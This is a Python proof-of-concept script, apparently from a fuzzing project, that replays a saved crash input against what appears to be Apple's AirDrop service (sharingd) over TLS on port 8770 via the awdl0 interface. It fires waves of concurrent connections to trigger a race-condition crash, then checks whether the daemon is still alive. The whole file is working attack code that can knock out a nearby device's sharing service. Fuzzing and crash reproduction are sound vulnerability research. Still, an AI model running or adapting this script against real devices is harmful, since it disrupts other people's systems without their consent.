#!/usr/bin/env python3
"""Send id_000010 via concurrent connections to trigger race condition crash."""
import sys, socket, ssl, pickle, time, threading, concurrent.futures

TARGET = sys.argv[1] if len(sys.argv) > 1 else "fe80::2075:20ff:fe1a:9ed8"
CRASH_FILE = "airfuzz_output/crashes/id_000010.pkl"
CONCURRENCY = 10  # simultaneous connections
WAVES = 10        # number of waves

with open(CRASH_FILE, "rb") as f:
    entry = pickle.load(f)

from airfuzz.protocol.encoder import encode_input
payload = encode_input(entry.input)
scope = socket.if_nametoindex('awdl0')

print(f"Payload: {len(payload)} bytes, Target: {TARGET}")
print(f"Concurrency: {CONCURRENCY}, Waves: {WAVES}")
print()

results = {"ok": 0, "timeout": 0, "reset": 0, "refused": 0, "error": 0}
lock = threading.Lock()
crash_detected = threading.Event()

def send_one(wave, idx):
    if crash_detected.is_set():
        return
    try:
        raw = socket.socket(socket.AF_INET6, socket.SOCK_STREAM)
        raw.settimeout(5)
        raw.setsockopt(socket.SOL_SOCKET, 0x1104, 1)
        raw.connect((TARGET, 8770, 0, scope))
        
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        tls = ctx.wrap_socket(raw, server_hostname=None)
        
        tls.sendall(payload)
        
        try:
            resp = tls.recv(4096)
            status = resp.split(b'\r\n')[0].decode() if resp else "empty"
        except (socket.timeout, ssl.SSLError):
            status = "timeout"
        except ConnectionResetError:
            status = "CONN_RESET"
        
        tls.close()
        raw.close()
        
        with lock:
            if "200" in status:
                results["ok"] += 1
            elif "timeout" in status.lower():
                results["timeout"] += 1
            elif "RESET" in status:
                results["reset"] += 1
                crash_detected.set()
            else:
                results["error"] += 1
        
        return status
        
    except ConnectionRefusedError:
        with lock:
            results["refused"] += 1
            crash_detected.set()
        return "REFUSED"
    except Exception as e:
        with lock:
            results["error"] += 1
        return f"ERR:{e}"


for wave in range(WAVES):
    if crash_detected.is_set():
        break
    
    print(f"  Wave {wave+1}/{WAVES}: sending {CONCURRENCY} concurrent requests...")
    
    with concurrent.futures.ThreadPoolExecutor(max_workers=CONCURRENCY) as pool:
        futures = [pool.submit(send_one, wave, i) for i in range(CONCURRENCY)]
        statuses = [f.result() for f in concurrent.futures.as_completed(futures)]
    
    # Summarize this wave
    ok = sum(1 for s in statuses if s and "200" in str(s))
    bad = sum(1 for s in statuses if s and "200" not in str(s))
    print(f"    -> {ok} OK, {bad} non-OK: {[s for s in statuses if s and '200' not in str(s)]}")
    
    if crash_detected.is_set():
        print(f"\n  *** CRASH SIGNAL DETECTED in wave {wave+1}! ***")
        break

# Verify if sharingd is still alive
print(f"\nResults: {results}")
print("\nVerifying sharingd liveness...")
time.sleep(2)

for attempt in range(3):
    try:
        raw = socket.socket(socket.AF_INET6, socket.SOCK_STREAM)
        raw.settimeout(5)
        raw.setsockopt(socket.SOL_SOCKET, 0x1104, 1)
        raw.connect((TARGET, 8770, 0, scope))
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        tls = ctx.wrap_socket(raw, server_hostname=None)
        
        import plistlib
        body = plistlib.dumps({"SenderComputerName": "test"}, fmt=plistlib.FMT_BINARY)
        normal_req = (
            f"POST /Discover HTTP/1.1\r\n"
            f"Content-Length: {len(body)}\r\n"
            f"Content-Type: application/octet-stream\r\n"
            f"Connection: close\r\n\r\n"
        ).encode() + body
        tls.sendall(normal_req)
        resp = tls.recv(4096)
        status = resp.split(b'\r\n')[0].decode() if resp else "no response"
        tls.close()
        raw.close()
        print(f"  Liveness check {attempt+1}: {status}")
        if "200" in status:
            print("  sharingd is ALIVE")
            break
    except Exception as e:
        print(f"  Liveness check {attempt+1}: FAILED - {e}")
        if attempt == 2:
            print("  *** sharingd appears DOWN! ***")
    time.sleep(2)
